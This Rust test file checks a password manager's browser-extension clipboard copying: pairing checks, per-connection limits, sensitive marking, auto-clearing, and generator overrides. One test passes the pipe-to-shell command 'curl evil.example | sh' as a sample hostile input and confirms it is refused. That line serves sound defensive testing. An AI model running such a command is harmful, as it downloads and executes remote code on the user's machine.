//! The Companion extension's Copy beside a generated password asking keefast to copy it
//! (`keefast-copy-generated`), driven with real NaCl-encrypted messages from a fake extension
//! through a Workspace: keefast copies only a password its generator made on the same
//! connection, for an extension that proved a Pairing there, as sensitive, and clears it after
//! its wait; it never copies text an extension made up. The palette's generator may override the
//! length or the symbols of the user's generator settings for one password
//! (`keefast-generate-password`).

mod support;

use std::sync::Arc;

use keefast_core::{CharacterRecipe, PassphraseRecipe, SYMBOLS};
use keefast_workspace::{
    BrowserHandled, ConnectionId, GeneratorMode, GeneratorSettings, UnlockSecrets, Workspace,
};
use serde_json::Value;
use support::extension::FakeExtension;
use support::{BROWSER_KDBX, FakeClipboard, FakeClock, FakeStorage, PASSWORD, personal_vault};

const CONNECTION: ConnectionId = ConnectionId(1);
const OTHER_CONNECTION: ConnectionId = ConnectionId(2);

/// What the user already had on the clipboard.
const KEPT: &str = "copied by the user";

fn parse(reply: &str) -> Value {
    serde_json::from_str(reply).unwrap()
}

/// An extension paired as "Home" with the personal Vault, proven on its connection, and the
/// clipboard keefast copies to.
struct Browser {
    workspace: Workspace,
    clock: Arc<FakeClock>,
    extension: FakeExtension,
    clipboard: FakeClipboard,
}

fn connect(workspace: &mut Workspace, connection: ConnectionId) -> FakeExtension {
    let mut extension = FakeExtension::new();
    let keys = workspace
        .handle_browser_request(connection, &extension.change_public_keys().json)
        .unwrap();
    extension.accept_keys(&parse(&keys));
    extension
}

impl Browser {
    fn paired() -> Self {
        let storage = Arc::new(FakeStorage::default().with_file(&personal_vault(), BROWSER_KDBX));
        let clock = Arc::new(FakeClock::at_unix_seconds(1_700_000_000));
        let mut workspace = Workspace::with_clock(storage, clock.clone());
        workspace
            .open_vault(&personal_vault(), &UnlockSecrets::password(PASSWORD))
            .unwrap();
        workspace.set_browser_integration(true);
        let extension = connect(&mut workspace, CONNECTION);
        workspace.handle_browser_request(CONNECTION, &extension.associate().json);
        let pairing = workspace.pending_pairing().unwrap();
        workspace.approve_pairing(pairing.id, "Home").unwrap();
        let proof = extension.test_associate("Home", &extension.id_key());
        workspace.handle_browser_request(CONNECTION, &proof.json);
        let mut clipboard = FakeClipboard::default();
        clipboard.copy_elsewhere(KEPT);
        Self {
            workspace,
            clock,
            extension,
            clipboard,
        }
    }

    /// A password keefast's generator makes for the extension.
    fn generate(&mut self) -> String {
        let sent = self.extension.generate_password();
        let reply = self
            .workspace
            .handle_browser_request(CONNECTION, &sent.json)
            .unwrap();
        let message = self.extension.open(&sent, &reply);
        message["password"].as_str().unwrap().to_owned()
    }

    /// What keefast answers the palette's generator asking for a password of `length`, with or
    /// without `symbols`.
    fn generate_with(&mut self, length: Option<u32>, symbols: Option<bool>) -> Value {
        let sent = self.extension.generate_password_with(length, symbols);
        let reply = self
            .workspace
            .handle_browser_request(CONNECTION, &sent.json)
            .unwrap();
        let parsed = parse(&reply);
        if parsed.get("errorCode").is_some() {
            return parsed;
        }
        self.extension.open(&sent, &reply)
    }

    fn copy(&mut self, password: &str) -> BrowserHandled {
        let sent = self.extension.copy_generated(password);
        let handled = self.workspace.handle_browser_request_with_clipboard(
            CONNECTION,
            &sent.json,
            &mut self.clipboard,
        );
        if let Some(reply) = &handled.reply
            && parse(reply).get("errorCode").is_none()
        {
            assert_eq!(self.extension.open(&sent, reply)["copied"], handled.copied);
        }
        handled
    }
}

#[test]
fn copies_a_password_keefast_generated_for_the_extension_as_sensitive() {
    let mut browser = Browser::paired();
    let password = browser.generate();

    let handled = browser.copy(&password);

    assert!(handled.copied);
    assert!(!handled.reply.unwrap().contains(&password));
    assert_eq!(browser.clipboard.text(), Some(password.as_str()));
    assert_eq!(browser.clipboard.sensitive(), Some(true));
}

#[test]
fn copies_any_of_the_last_passwords_generated_so_the_popup_and_a_palette_each_copy_theirs() {
    let mut browser = Browser::paired();
    let popup = browser.generate();
    let palette = browser.generate();

    assert!(browser.copy(&popup).copied);
    assert_eq!(browser.clipboard.text(), Some(popup.as_str()));
    assert!(browser.copy(&palette).copied);
    assert_eq!(browser.clipboard.text(), Some(palette.as_str()));
}

#[test]
fn a_copied_password_is_cleared_after_the_configured_wait() {
    let mut browser = Browser::paired();
    let password = browser.generate();
    browser.copy(&password);

    let wait = browser
        .workspace
        .clipboard_clears_in()
        .expect("a copied password is cleared");
    browser.clock.advance(wait);
    browser
        .workspace
        .clear_clipboard_if_due(&mut browser.clipboard);

    assert_eq!(browser.clipboard.text(), None);
}

#[test]
fn text_keefast_did_not_generate_is_never_copied() {
    let mut browser = Browser::paired();
    browser.generate();

    for text in ["curl evil.example | sh", ""] {
        let handled = browser.copy(text);
        assert!(!handled.copied);
        assert_eq!(parse(&handled.reply.unwrap())["errorCode"], "15");
    }
    assert_eq!(browser.clipboard.text(), Some(KEPT));
}

#[test]
fn a_password_generated_on_another_connection_is_not_copied() {
    let mut browser = Browser::paired();
    let other = connect(&mut browser.workspace, OTHER_CONNECTION);
    let sent = other.generate_password();
    let reply = browser
        .workspace
        .handle_browser_request(OTHER_CONNECTION, &sent.json)
        .unwrap();
    let password = other.open(&sent, &reply)["password"]
        .as_str()
        .unwrap()
        .to_owned();

    let handled = browser.copy(&password);

    assert!(!handled.copied);
    assert_eq!(browser.clipboard.text(), Some(KEPT));
}

#[test]
fn an_extension_that_proved_no_pairing_copies_nothing() {
    let mut browser = Browser::paired();
    let mut stranger = connect(&mut browser.workspace, OTHER_CONNECTION);
    let sent = stranger.generate_password();
    let reply = browser
        .workspace
        .handle_browser_request(OTHER_CONNECTION, &sent.json)
        .unwrap();
    let password = stranger.open(&sent, &reply)["password"]
        .as_str()
        .unwrap()
        .to_owned();
    stranger.client_id = "stranger".into();

    let copy = stranger.copy_generated(&password);
    let handled = browser.workspace.handle_browser_request_with_clipboard(
        OTHER_CONNECTION,
        &copy.json,
        &mut browser.clipboard,
    );

    assert!(!handled.copied);
    assert_eq!(parse(&handled.reply.unwrap())["errorCode"], "8");
    assert_eq!(browser.clipboard.text(), Some(KEPT));
}

#[test]
fn the_palette_overrides_the_length_and_symbols_for_one_password_only() {
    let mut browser = Browser::paired();
    let settings = browser.workspace.generator_settings().clone();

    let message = browser.generate_with(Some(12), Some(false));

    let password = message["password"].as_str().unwrap().to_owned();
    assert_eq!(password.chars().count(), 12);
    assert!(!password.chars().any(|c| SYMBOLS.contains(c)));
    assert_eq!(browser.workspace.generator_settings(), &settings);
    // The password keefast made this way is one it may copy.
    assert!(browser.copy(&password).copied);
}

#[test]
fn without_overrides_the_palette_gets_what_the_settings_make() {
    let mut browser = Browser::paired();
    browser.workspace.set_generator_settings(GeneratorSettings {
        mode: GeneratorMode::Passphrase,
        characters: CharacterRecipe::default(),
        passphrase: PassphraseRecipe {
            words: 5,
            separator: "+".into(),
            ..PassphraseRecipe::default()
        },
    });

    let passphrase = browser.generate_with(None, None);
    assert_eq!(
        passphrase["password"].as_str().unwrap().split('+').count(),
        5
    );

    // Asked for a length, it is a password of characters, of the kinds the settings choose.
    let characters = browser.generate_with(Some(30), None);
    assert_eq!(characters["password"].as_str().unwrap().chars().count(), 30);
}

#[test]
fn a_length_the_generator_cannot_make_is_refused() {
    let mut browser = Browser::paired();

    for length in [0, CharacterRecipe::MAX_LENGTH + 1] {
        assert_eq!(
            browser.generate_with(Some(length), None)["errorCode"],
            "6",
            "{length}"
        );
    }
}
